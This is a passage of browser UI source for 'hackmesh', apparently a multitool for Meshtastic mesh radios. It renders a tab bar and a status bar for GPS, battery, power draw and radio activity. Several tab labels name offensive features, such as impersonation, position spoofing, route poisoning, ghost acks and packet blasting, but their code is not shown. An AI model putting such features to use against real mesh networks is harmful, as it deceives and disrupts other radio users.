      el("button", { class: "btn", onclick: () => mapRedraw(true), title: "re-plot + fit" }, "refresh"),
      el("span", { class: "dim", style: "margin-left:auto" }, () => mapState.status || "loading OpenStreetMap…"),
    ]),
    lContainer,
    el("p", { class: "dim" }, "green = RX / orange = TX geotag (where you heard it) · purple = decoded POSITION_APP node. OSM tiles need internet."),
  ]);
}
// Auto-replot when new geotagged packets arrive (only while the map tab is up + ready).
effect(() => { ui.packets.length; if (ui.tab === "map" && mapState.ready) mapRedraw(false); });

// Tab icons (emoji, keyed by tab id incl. the tool ids). Prepended to the label.
const TAB_ICONS = {
  analyzer: "📡", map: "🗺️", blast: "💥", trkill: "☠️", chat: "💬", covert: "🕶️",
  ghostack: "👻", routepoison: "🧭", squat: "🪤", networking: "🌐", nodes: "🗂️",
  impersonate: "🎭", position: "📍", collision: "🧬", settings: "⚙️", gps: "🛰️",
  microsd: "💾", screen: "🖥️", log: "📜",
};
const TABS = {
  analyzer: { label: "packet analyzer", view: analyzerTab },
  map: { label: "map", view: mapTab },
  ...Object.fromEntries(TOOLS.map((t) => [t.id, { label: t.label, view: t.view }])),
  networking: { label: "networking", view: networkingTab },
  nodes: { label: "node db", view: nodesTab },
  impersonate: { label: "impersonate", view: impersonateTab },
  position: { label: "position spoof", view: positionTab },
  collision: { label: "collision", view: collisionTab },
  settings: { label: "settings", view: settingsTab },
  gps: { label: "gps & rtc", view: gpsRtcTab },
  microsd: { label: "microsd", view: microsdTab },
  screen: { label: "screen", view: screenTab },
  log: { label: "log", view: logTab },
};

function main() {
  return el("div", { class: "main" }, [
    el(
      "div",
      { class: "tabbar" },
      Object.entries(TABS).map(([k, t]) =>
        el("button", { class: () => "tab" + (ui.tab === k ? " active" : ""), onclick: () => (ui.tab = k) },
          (TAB_ICONS[k] ? TAB_ICONS[k] + " " : "") + t.label)
      )
    ),
    el("div", { class: "tabbody" }, when(() => ui.tab, (k) => TABS[k].view())),
  ]);
}

const root = typeof document !== "undefined" && document.getElementById("app");
if (root)
  mount(root, () => [
    el("header", { class: "topbar" }, [
      el("span", { class: "brand" }, "hackmesh"),
      el("span", { class: "tagline" }, "meshtastic multitool"),
      el("span", { class: "tagline", title: "build (git commit)" }, "#" + HM_VERSION),
      el("div", { class: "sysbar" }, [
        // GPS: off / silent(⚠, powered but no NMEA) / streaming N sats / fix
        el("span", { class: () => sys.gfix ? "sysind on" : sys.gEnabled ? " sysind warn" : "sysind" },
          () => {
            if (!sys.gEnabled) return "GPS off";
            const live = sys.gLink >= 0 && sys.gLink < 3000;
            if (!live) return "GPS ⚠";  // powered but not talking (silent/dead)
            return "GPS " + sys.gsats + (sys.gfix ? "" : "…");  // streaming; … until a fix
          }),
        // battery: SoC % + charging bolt
        el("span", { class: () => "sysind" + (sys.charging ? " on" : sys.battPresent && sys.soc <= 15 ? " warn" : "") },
          () => sys.battPresent ? sys.soc + "%" + (sys.charging ? "⚡" : "") : "batt —"),
        // power draw (signed mA) + gauge time-to-empty — watch it drop with the screen off
        el("span", { class: () => "sysind" + (sys.currentMa < 0 ? "" : sys.currentMa > 0 ? " on" : ""),
          title: "battery current (− = draw, + = charge) · gauge time-to-empty" },
          () => {
            if (!sys.battPresent || !sys.currentMa) return "";
            const ma = (sys.currentMa > 0 ? "+" : "") + sys.currentMa + "mA";
            const t = sys.tteMin;
            const life = (sys.currentMa < 0 && t && t < 0xffff) ? " · " + (t >= 60 ? Math.floor(t / 60) + "h" + (t % 60 ? (t % 60) + "m" : "") : t + "m") : "";
            return ma + life;
          }),
        // radio activity in the last ~2s (poll cadence)
        el("span", { class: () => { const t = sys.txAgo >= 0 && sys.txAgo < 2000, r = sys.rxAgo >= 0 && sys.rxAgo < 2000; return "sysind" + (t ? " warn" : r ? " on" : ""); } },
          () => (sys.txAgo >= 0 && sys.txAgo < 2000) ? "▲TX" : (sys.rxAgo >= 0 && sys.rxAgo < 2000) ? "▼RX" : "· rf"),
        el("button", { class: "btn xs", onclick: toggleTheme,
          title: "light/dark theme — saved on the device (over USB: this browser only)" },
          () => (theme.name === "dark" ? "☾ dark" : "☀ light")),
        el("button", { class: () => "btn xs" + (conn.serial ? " on" : ""), onclick: connectSerial,
          title: "drive the node over USB serial (no WiFi) — Chrome/Edge/recent Firefox, HTTPS" },
          () => (conn.serial ? "● USB" : "USB")),
        el("span", { class: () => "link link-" + linkCls() }, () => "● " + ui.status),
        el("span", { class: "sysind warn" }, () => theme.err),
      ]),
    ]),
    el("div", { class: "layout" }, [sidebar(), resizer(), main()]),
  ]);

// Keep the virtual-window height (vp.h) synced to the list's ACTUAL height —
// otherwise it stays at the 400px default and renders too few rows until the
// first scroll bumps it (worse the taller the screen). ResizeObserver covers
// initial layout, window resize, and the fluid-font reflow.
if (root && typeof ResizeObserver === "function") {
  requestAnimationFrame(() => {
    const pl = document.querySelector(".packet-list");
    if (!pl) return;
    const upd = () => { measureRowH(); vp.h = pl.clientHeight; };
    new ResizeObserver(upd).observe(pl);
    upd();
  });
}
